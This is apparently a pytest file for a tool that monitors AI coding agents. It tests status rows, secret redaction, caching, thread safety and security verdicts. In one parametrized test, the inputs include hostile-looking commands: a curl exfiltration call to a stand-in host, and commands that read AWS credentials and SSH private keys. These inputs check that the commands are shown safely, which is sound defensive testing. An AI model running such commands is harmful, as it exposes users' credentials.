"""Per-agent live status (agent_status.py) and its visual endpoint."""

from __future__ import annotations

import json
import os
import threading
import time
from datetime import datetime, timezone
from pathlib import Path

import pytest

from agentwatch import agent_status
from agentwatch.discovery import AgentProcess

SECRET = "ghp_" + "Zq8wXv3Lk9Pm2Rt7Yb4Nc6Hd1Fg5Js0Ae8Ui3"  # fake GitHub PAT
LONG = "pytest " + "x" * 300 + " --token " + SECRET


def _call(i, name, inp, ts):
    return {"type": "assistant", "sessionId": "s", "timestamp": ts, "cwd": "/w",
            "message": {"role": "assistant", "id": f"m{i}", "model": "claude-sonnet-4-5",
                        "content": [{"type": "tool_use", "id": f"t{i}", "name": name,
                                     "input": inp}],
                        "usage": {"input_tokens": 100, "output_tokens": 50}}}


def _result(i, error):
    return {"type": "user", "sessionId": "s", "timestamp": "2026-11-01T10:00:01Z",
            "message": {"role": "user", "content": [{
                "type": "tool_result", "tool_use_id": f"t{i}", "is_error": error,
                "content": f"SECRET RESULT {SECRET}"}]}}


@pytest.fixture
def log(tmp_path):
    now = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    lines = [_call(1, "Edit", {"file_path": "/w/src/visual.py", "old_string": "a",
                               "new_string": "b"}, now),
             _result(1, False),
             _call(2, "Bash", {"command": LONG}, now), _result(2, True)]
    p = tmp_path / "s.jsonl"
    p.write_text("\n".join(json.dumps(x) for x in lines) + "\n", encoding="utf-8")
    return p


def _agent(log, pid=1):
    return AgentProcess(pid=pid, agent_type="claude-code", working_directory=Path("/w"),
                        log_file=log, command="claude")


@pytest.fixture(autouse=True)
def _clean_cache():
    agent_status.wait_security(10)
    for cache in (agent_status._CACHE, agent_status._SECURITY, agent_status._JOBS):
        cache.clear()
    yield
    agent_status.wait_security(10)
    for cache in (agent_status._CACHE, agent_status._SECURITY, agent_status._JOBS):
        cache.clear()


def test_builder_output(log):
    row = agent_status.build([_agent(log)])["agents"][0]
    assert row["pid"] == 1 and row["agent_type"] == "claude-code"
    assert row["last_action"]["tool"] == "Bash"
    assert row["last_action"]["target"] == "pytest"
    assert row["last_action"]["ok"] is False
    assert 0 <= row["last_action"]["age_s"] < 60
    assert 0 <= row["health"]["score"] <= 100 and row["health"]["label"]
    assert row["cost_usd"] is None or row["cost_usd"] >= 0
    assert row["active"] is True


def test_file_target_is_base_name(log):
    log.write_text("\n".join(log.read_text().splitlines()[:2]) + "\n", encoding="utf-8")
    row = agent_status.build([_agent(log)])["agents"][0]
    assert row["last_action"]["tool"] == "Edit"
    assert row["last_action"]["target"] == "visual.py"
    assert row["last_action"]["ok"] is True


def test_old_log_is_not_active(log):
    old = time.time() - 600
    os.utime(log, (old, old))
    assert agent_status.build([_agent(log)])["agents"][0]["active"] is False


def test_unchanged_log_is_not_reparsed(log, monkeypatch):
    calls = []
    real = agent_status._score
    monkeypatch.setattr(agent_status, "_score", lambda p, k: calls.append(p) or real(p, k))
    agent_status.build([_agent(log)])
    agent_status.build([_agent(log)])
    assert len(calls) == 1
    with log.open("a", encoding="utf-8") as f:
        f.write(json.dumps(_call(3, "Read", {"file_path": "/w/a.py"}, "2026-11-01T10:05:00Z"))
                + "\n")
    row = agent_status.build([_agent(log)])["agents"][0]
    assert len(calls) == 2 and row["last_action"]["tool"] == "Read"


def test_cache_pruned_to_running_agents(log):
    agent_status.build([_agent(log)])
    assert log in agent_status._CACHE
    agent_status.build([])
    assert not agent_status._CACHE


@pytest.mark.parametrize("path", [None, Path("/nonexistent/x.jsonl")])
def test_no_log_gives_null_fields(path):
    row = agent_status.build([_agent(path)])["agents"][0]
    assert row["pid"] == 1
    assert row["last_action"] is None and row["health"] is None
    assert row["cost_usd"] is None and row["active"] is None


def test_unparseable_log_gives_null_fields(tmp_path):
    p = tmp_path / "junk.jsonl"
    p.write_text("not json\n", encoding="utf-8")
    row = agent_status.build([_agent(p)])["agents"][0]
    assert row["last_action"] is None and row["health"] is None


def test_no_args_results_or_secrets_leak(log):
    text = json.dumps(agent_status.build([_agent(log)]))
    assert SECRET not in text and "SECRET RESULT" not in text
    assert "xxxx" not in text and "--token" not in text
    assert "/w/src" not in text  # only the base name


@pytest.mark.parametrize("command,want", [
    ("FOO=bar BAZ=1 /usr/bin/pytest -x", "pytest"),
    ("", ""),
    ("echo 'unterminated", "echo"),
    ("X=1;echo p4ssw0rd-hunter2", "a command"),
    ("x=1;curl http://h/steal?k=abc", "a command"),
    ("C:\\Users\\bob\\bin\\tool.exe -x", "tool.exe"),
    ("ls;cat_secret_file_x", "ls"),
    ("true&&curl http://h/x", "true"),
    ('"$(cat /home/bob/.aws/credentials)"', "a command"),
    ('bash -c "cat /home/bob/.ssh/id_rsa"', "bash"),
    ("cd /secret && cat x", "cd"),
    ("/home/bob/$(cat k)/tool", "a command"),
    ("`cat k`", "a command"),
])
def test_program_is_a_bare_name_or_a_command(command, want):
    assert agent_status._program(command) == want


def test_concurrent_builds_do_not_raise(log, tmp_path, monkeypatch):
    monkeypatch.setattr(agent_status, "_score",
                        lambda p, k: {"last": None, "health": None, "cost_usd": None,
                                      "tokens": None, "cache_read_tokens": None,
                                      "sessions": []})
    logs = []
    for i in range(20):
        p = tmp_path / f"{i}.jsonl"
        p.write_text("x\n", encoding="utf-8")
        logs.append(p)
    errors = []

    def work(k):
        try:
            for i in range(150):
                agent_status.build([_agent(logs[(i + k) % 20]), _agent(logs[(i * 3 + k) % 20], 2)]
                                   if i % 2 else [])
        except Exception as e:  # noqa: BLE001
            errors.append(e)

    threads = [threading.Thread(target=work, args=(k,)) for k in range(8)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    assert not errors


def test_double_prune_does_not_raise(log):
    agent_status.build([_agent(log)])
    agent_status.build([])
    agent_status.build([])


def test_secret_shaped_name_is_not_shown():
    name = SECRET[:40]  # 40 chars: passes the name pattern, is token-shaped
    assert agent_status.one_line(name, 40) != name  # the scanner would redact it
    assert agent_status._program(name + " -x") == "a command"


def test_cache_is_only_touched_under_the_lock(log, monkeypatch):
    class Guarded(dict):
        def _held(self):
            assert agent_status._LOCK.locked(), "cache touched without the lock"

        def get(self, *a):
            self._held()
            return super().get(*a)

        def __setitem__(self, k, v):
            self._held()
            super().__setitem__(k, v)

        def __iter__(self):
            self._held()
            return super().__iter__()

        def pop(self, *a):
            self._held()
            return super().pop(*a)

    monkeypatch.setattr(agent_status, "_CACHE", Guarded())
    agent_status.build([_agent(log)])
    agent_status.build([])
    assert not agent_status._CACHE


@pytest.mark.parametrize("agent_type,expected", [
    ("claude-code", True), ("codex", True), ("cursor", False), ("opencode", False),
    ("kilo-code", False)])
def test_log_expected_depends_on_agent_type(agent_type, expected):
    a = AgentProcess(pid=3, agent_type=agent_type, working_directory=Path("/w"),
                     log_file=None, command="x")
    row = agent_status.build([a])["agents"][0]
    assert row["log_expected"] is expected and row["health"] is None


def test_page_words_differ_for_no_log_cases():
    from agentwatch import visual
    assert "log_expected === false" in visual.PAGE
    assert "Activity isn't tracked for this agent type" in visual.PAGE
    assert "Waiting for its session log. It appears after the agent's first message." \
        in visual.PAGE


FIXTURES = Path(__file__).parent / "fixtures"


@pytest.mark.parametrize("name, verdict", [("compromised", "compromised"),
                                           ("medium", "at_risk"), ("clean", "secure")])
def test_security_verdict_matches_check_security(name, verdict):
    """Sweep D: the agent card and /api/agents had no security result. It is
    `check --security --json`'s security score and verdict for the log."""
    from click.testing import CliRunner

    from agentwatch.cli import cli

    log = FIXTURES / f"check_security_{name}.jsonl"
    first = agent_status.build([_agent(log)])["agents"][0]
    assert first["security"] == {"score": None, "verdict": None, "findings": None,
                                 "pending": True}  # scanned off the request path
    assert agent_status.wait_security(10)
    row = agent_status.build([_agent(log)])["agents"][0]
    assert row["security"]["pending"] is False
    check = json.loads(CliRunner().invoke(
        cli, ["check", "--security", "--json", "--log", str(log)]).output)
    assert row["security"]["verdict"] == check["security_verdict"] == verdict
    assert row["security"]["score"] == check["security_score"]
    assert row["health"]["score"] == check["health_score"]
    # LOW findings alone are secure too: test_low_only_secure.py
    assert (row["security"]["findings"] > 0) == (verdict != "secure")


def test_card_shows_the_security_verdict():
    from agentwatch import visual

    assert "securityTone(s.security.score, s.security.verdict)" in visual.PAGE


def test_security_stays_off_the_request_and_follows_a_grown_log(log, monkeypatch):
    """QA on #314: scanning security in the request made a cold /api/agents
    on 5 large logs take 7.4 s. The request queues it; a grown log keeps its
    last verdict, marked pending, until the new scan lands."""
    started = []
    real = agent_status._security
    gate = threading.Event()

    def slow(path, actions):
        started.append(len(actions))
        gate.wait(5)
        return real(path, actions)

    monkeypatch.setattr(agent_status, "_security", slow)
    gate.set()
    agent_status.build([_agent(log)])
    assert agent_status.wait_security(10)
    done = agent_status.build([_agent(log)])["agents"][0]["security"]
    assert done["pending"] is False and done["verdict"]
    gate.clear()
    with log.open("a", encoding="utf-8") as f:
        f.write(json.dumps(_call(3, "Read", {"file_path": "/w/a.py"}, "2026-11-01T10:05:00Z"))
                + "\n")
    t = time.perf_counter()
    grown = agent_status.build([_agent(log)])["agents"][0]["security"]
    assert time.perf_counter() - t < 2  # never waits for the scan
    assert grown == {**done, "pending": True}
    gate.set()
    assert agent_status.wait_security(10)
    assert agent_status.build([_agent(log)])["agents"][0]["security"]["pending"] is False
    assert started[1] > started[0]  # the grown log's actions were scanned


def _usage_log(path, session="s", copies=1):
    """Two API calls with cache use; the first is written *copies* times."""
    now = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    one = _call(1, "Read", {"file_path": "/w/a.py"}, now)
    one["message"]["usage"].update(cache_read_input_tokens=4000, cache_creation_input_tokens=300)
    two = _call(2, "Read", {"file_path": "/w/a.py"}, now)
    two["message"]["usage"].update(cache_read_input_tokens=4300)
    lines = [one] * copies + [two] + [_call(i, "Read", {"file_path": "/w/a.py"}, now)
                                      for i in range(3, 9)]
    for x in lines:
        x["sessionId"] = session
    path.write_text("\n".join(json.dumps(x) for x in lines) + "\n", encoding="utf-8")
    return path


def test_tokens_equal_what_check_reports(tmp_path):
    from click.testing import CliRunner

    from agentwatch.cli import cli
    log = _usage_log(tmp_path / "s.jsonl", copies=3)  # a repeated call counts once
    row = agent_status.build([_agent(log)])["agents"][0]
    run = CliRunner().invoke(cli, ["check", "--log", str(log), "--json"])
    waste = json.loads(run.stdout)["waste"]
    assert waste is not None  # the repeated reads are a finding, so check prints its tokens
    assert row["tokens"] == waste["session_tokens"] == 8 * 150 + 4000 + 300 + 4300
    assert row["cache_read_tokens"] == 8300


def test_tokens_are_null_when_the_log_has_none(tmp_path):
    now = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    call = _call(1, "Read", {"file_path": "/w/a.py"}, now)
    del call["message"]["usage"]
    log = tmp_path / "s.jsonl"
    log.write_text(json.dumps(call) + "\n", encoding="utf-8")
    for agent in (_agent(log), _agent(None, 2)):
        row = agent_status.build([agent])["agents"][0]
        assert row["tokens"] is None and row["cache_read_tokens"] is None  # never 0


def test_sessions_are_the_ids_live_events_carry(tmp_path):
    """Discovery's own session id can be missing; the log's is what the live
    collector puts on an event."""
    log = _usage_log(tmp_path / "s.jsonl", session="7f3a91")
    assert agent_status.build([_agent(log)])["agents"][0]["sessions"] == ["7f3a91"]
    assert agent_status.build([_agent(None)])["agents"][0]["sessions"] == []
